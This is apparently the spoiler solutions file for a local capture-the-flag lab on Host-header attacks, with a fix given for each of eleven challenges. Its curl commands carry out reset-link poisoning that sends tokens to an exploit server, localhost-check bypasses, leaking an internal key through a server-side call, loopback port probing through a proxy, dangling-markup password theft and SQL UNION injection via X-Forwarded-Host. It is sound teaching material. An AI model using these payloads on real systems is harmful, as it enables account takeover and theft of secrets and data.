# Solutions · Host header attacks (Gantry)

Spoilers. Flags are random for every new container, so this file shows the requests that get
each one. `tests/solve.py` does the same.

Gantry: `http://127.0.0.1:8500` · Gantry Edge: `http://127.0.0.1:8502` · Exploit server: `http://localhost:8501`

Run this once. It moves to a scratch folder and defines four helpers.

```bash
B=http://127.0.0.1:8500; G=http://127.0.0.1:8502; E=http://localhost:8501; M=localhost:8501
cd "$(mktemp -d)"
flag() { grep -o 'FLAG{[^}]*}'; }
wipe() { curl -s -o /dev/null "$E/_/clear" -d ''; }
log() { curl -s "$E/_/state.json"; }
take() {
  wipe
  curl -s -o /dev/null "$B/$1/forgot" -d "username=$2" -H "$3" "${@:4}"
  T=$(log | grep -o 'token=[0-9a-f]*' | head -1 | cut -d= -f2)
  curl -s -o /dev/null "$B/$1/reset" -d "token=$T" -d 'password=Tuesday-2026x' "${@:4}"
  curl -s -L -c "$1.txt" -b "$1.txt" "$B/$1" -d "username=$2" -d 'password=Tuesday-2026x' "${@:4}" | flag
}
```

`wipe` empties the exploit server's log and `log` prints it, newest request first.
`take PORTAL USER HEADER` asks the portal for a new password in somebody's name with one
extra header, reads the token from the link the mail gateway opened on the exploit server,
chooses a password with it on the real site and signs in. Anything after the header is sent
with all three requests. `flag` keeps the flag of whatever is piped into it.

| # | Challenge | What is trusted | What gets it |
|---|-----------|-----------------|--------------|
| 1 | A name nobody linked to | that nobody will ask for an unlinked name | `Host: staging.gantry.test` |
| 2 | The control room | the name asked for says where you are | `Host: localhost` |
| 3 | Marta's link | `Host`, when writing a link | `Host: localhost:8501` |
| 4 | Billing knows its name | `X-Forwarded-Host` over a checked `Host` | `X-Forwarded-Host: localhost:8501` |
| 5 | The bakery's back room | `Host` picks the site, the cookie only says "owner" | my cookie, `Host: quince.gantry.test` |
| 6 | The health check | `Host`, when the server calls itself | the call arrives at my server with its key |
| 7 | After the audit | `Forwarded`, once `X-Forwarded-Host` was removed | `Forwarded: host=localhost:8501` |
| 8 | What the edge can reach | `Host` is where the edge connects | `Host: 127.0.0.1:8509` |
| 9 | Only the port | whatever follows the colon | an unclosed `<a href='` in the port |
| 10 | The parking register | the name, inside a query | `UNION SELECT` in `X-Forwarded-Host` |
| 11 | The cage around the rack | a hidden name, `X-Forwarded-For`, `X-Forwarded-Prefix` | `X-Forwarded-Prefix: @localhost:8501` |

---

## 1 · A name nobody linked to

```bash
for n in www mail dev test staging beta admin; do echo "$n $(curl -s -o /dev/null -w '%{http_code}' -H "Host: $n.gantry.test" "$B/")"; done
curl -s -H 'Host: staging.gantry.test' "$B/" | flag
```

Every name under `gantry.test` that is not a site answers 404, so the one that answers 200
stands out. `www` is the site itself. The front page's source has a comment that mentions
staging, and any subdomain list has the word.

**Fix:** a site that is not for visitors does not belong on a public listener. Bind it
elsewhere or put real authentication in front: a name is not a secret.

## 2 · The control room

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$B/control"
curl -s -H 'Host: localhost' "$B/control" | flag
```

The page compares the `Host` header with `localhost`, on the idea that only somebody at the
console can ask for that name. Anybody can: the header is part of the request. From a browser
the header would be `localhost:8500`, which is why the page looks safe when it is tried by
hand.

**Fix:** check where the connection comes from (the socket's address), or better, serve the
page on a listener bound to loopback.

## 3 · Marta's link

```bash
take panel marta "Host: $M"
```

The panel writes `http://` + `Host` + `/panel/reset?token=...` into the message. With my
server's name in `Host`, Marta's link points at my server, the mail gateway opens it because
it points outside Gantry, and the token is in my log. The token is good on the real site.

To see it first with an account of your own:

```bash
curl -s -o /dev/null -c me.txt "$B/panel/join" -d "username=me$RANDOM" -d 'password=Tuesday-2026x'
U=$(curl -s -b me.txt "$B/panel" | grep -o 'signed in as [a-z0-9_]*' | cut -d' ' -f4)
curl -s -o /dev/null -H 'Host: example.org' "$B/panel/forgot" -d "username=$U"
curl -s -b me.txt "$B/panel/mailbox" | grep -o 'http://example.org[^&]*' | head -1
```

**Fix:** the site's address comes from configuration, never from the request.

## 4 · Billing knows its name

```bash
curl -s -o /dev/null -w '%{http_code}\n' -H "Host: $M" "$B/billing/forgot" -d 'username=ansel'
take billing ansel "X-Forwarded-Host: $M"
```

Billing answers 400 to a `Host` it does not know. When it writes a link, though, it prefers
`X-Forwarded-Host`, the header a load balancer uses to pass on the name the visitor asked
for. Nothing removes that header when the visitor sends it.

**Fix:** forwarded headers are only believed when the request comes from the proxy's
address, and the proxy overwrites them.

## 5 · The bakery's back room

```bash
curl -s -o /dev/null -c owner.txt "$B/builder" -d "name=mine$RANDOM"
C=$(grep gy_owner owner.txt | cut -f7)
curl -s -b "gy_owner=$C" -H 'Host: quince.gantry.test' "$B/owner" | flag
```

Building a site gives a cookie that says "this is an owner". The owner's page shows the notes
of the site it is being served as, and that is chosen by `Host`. The cookie is never compared
with the site.

curl chooses cookies from a jar by the name in the `Host` header, so with another `Host` the
jar sends nothing: the cookie is passed by hand, as `-b 'name=value'`.

**Fix:** the session says which site it belongs to, and `/owner` compares the two.

## 6 · The health check

```bash
wipe
curl -s -o /dev/null -H "Host: $M" "$B/uptime" -d ''
K=$(log | grep -o 'gk_[0-9a-f]*' | head -1)
curl -s -H "X-Gantry-Key: $K" "$B/internal/keys" | flag
```

The uptime page requests `http://` + `Host` + `/internal/ping` and sends the server's own key
along, because `/internal/` asks for it. With my server's name in `Host`, the health check
arrives at my server and the key is in the log. `/internal/keys` takes it from anybody.

**Fix:** a server that calls itself uses a fixed address (`127.0.0.1`), and a key that opens
internal pages is not a reason to leave them reachable from outside.

## 7 · After the audit

```bash
wipe
curl -s -o /dev/null -H "X-Forwarded-Host: $M" "$B/desk/forgot" -d 'username=petra'
log
take desk petra "Forwarded: host=$M"
```

The first request leaves the log empty: `X-Forwarded-Host` is no longer read. `Forwarded` is
the standard header for the same thing (RFC 7239), and the code that parses it stayed.

**Fix:** the same as in 4. Removing one header name leaves the idea in place.

## 8 · What the edge can reach

```bash
for p in $(seq 8500 8520); do echo "$p $(curl -s -o /dev/null -w '%{http_code}' -H "Host: 127.0.0.1:$p" "$G/")"; done
curl -s -H 'Host: 127.0.0.1:8509' "$G/" | flag
```

The edge sends Gantry's own names to the web server and takes any other name to be its own
origin: it connects to it. `127.0.0.1` is the machine the edge runs on, so the header walks
its loopback ports. A port where nothing listens answers 502; 8509 answers with the back
office.

**Fix:** a proxy has a list of backends. A name from the request never becomes an address to
connect to.

## 9 · Only the port

```bash
wipe
curl -s -o /dev/null "$B/webmail/forgot" -d 'username=orla' -H "X-Forwarded-Host: 127.0.0.1:\"><a href='//$M/c?"
P=$(log | grep -o 'password:%20%3Cb%3E[0-9a-f]*' | head -1 | sed 's/.*%3E//')
curl -s -L -c orla.txt -b orla.txt "$B/webmail" -d 'username=orla' -d "password=$P" | flag
```

Webmail accepts the name if it starts with `127.0.0.1` or `www.gantry.test` and lets anything
follow the colon. The message is HTML and the link is in double quotes:

```html
<a href="http://127.0.0.1:"><a href='//localhost:8501/c?/webmail">Sign in to webmail</a> ...
<p>Your new password: <b>…</b></p><p>If it wasn't you, ...
```

My `"` closes their attribute, `>` closes their tag, and my own `href='` is never closed, so
it runs to the next single quote in the message: the apostrophe of "wasn't". The new password
is in between, and the gateway requests the whole thing as an address. Apache would answer
400 to these characters in `Host`; it does not look inside `X-Forwarded-Host`.

**Fix:** take the address from configuration. If a host name has to be accepted, parse it and
compare name and port, and escape everything that goes into HTML.

## 10 · The parking register

```bash
curl -s -H "X-Forwarded-Host: x' UNION SELECT group_concat(sql, ' '), 'x' FROM sqlite_master-- " "$B/" | grep -o 'CREATE TABLE[^<]*'
curl -s -H "X-Forwarded-Host: x' UNION SELECT domain, auth_code FROM transfers WHERE domain LIKE 'millroad%'-- " "$B/" | flag
```

A name that is not one of Gantry's is looked up in the parking register, and the name goes
into the query as it comes: `WHERE domain = '<name>'`. The page prints two columns of the
first row, so a `UNION` with two columns shows whatever the register holds. One quote gives a
500 and two give the usual page, which is the test.

**Fix:** bind the parameter. A host name is input.

## 11 · The cage around the rack

```bash
for n in www mail dev staging intranet admin; do echo "$n $(curl -s -o /dev/null -w '%{http_code}' -H "Host: $n.gantry.test" "$B/")"; done
curl -s -H 'Host: intranet.gantry.test' "$B/" | grep -o 'This request comes from [0-9.]*'
take staff ops "X-Forwarded-Prefix: @$M" -H 'Host: intranet.gantry.test' -H 'X-Forwarded-For: 10.20.0.7'
```

Three small trusts in a row:

1. `intranet.gantry.test` is a site like any other on this server: it answers 403, not 404.
2. It wants the office network and reads the visitor's address from `X-Forwarded-For`.
3. The staff portal learned the lesson and writes links with a fixed name. It still pastes
   `X-Forwarded-Prefix` right after it, for the days the proxy mounts the site under a folder.
   `http://intranet.gantry.test` + `@localhost:8501` + `/staff/reset?token=...` is an address
   whose host is my server: what stands before the `@` is a user name.

`X-Forwarded-Prefix: .localhost:8501` works as well: the name becomes a subdomain of mine.

**Fix:** none of the three headers is information unless the proxy that adds it is the only
one who can. And a prefix is a path: it starts with `/` and has no `@`.
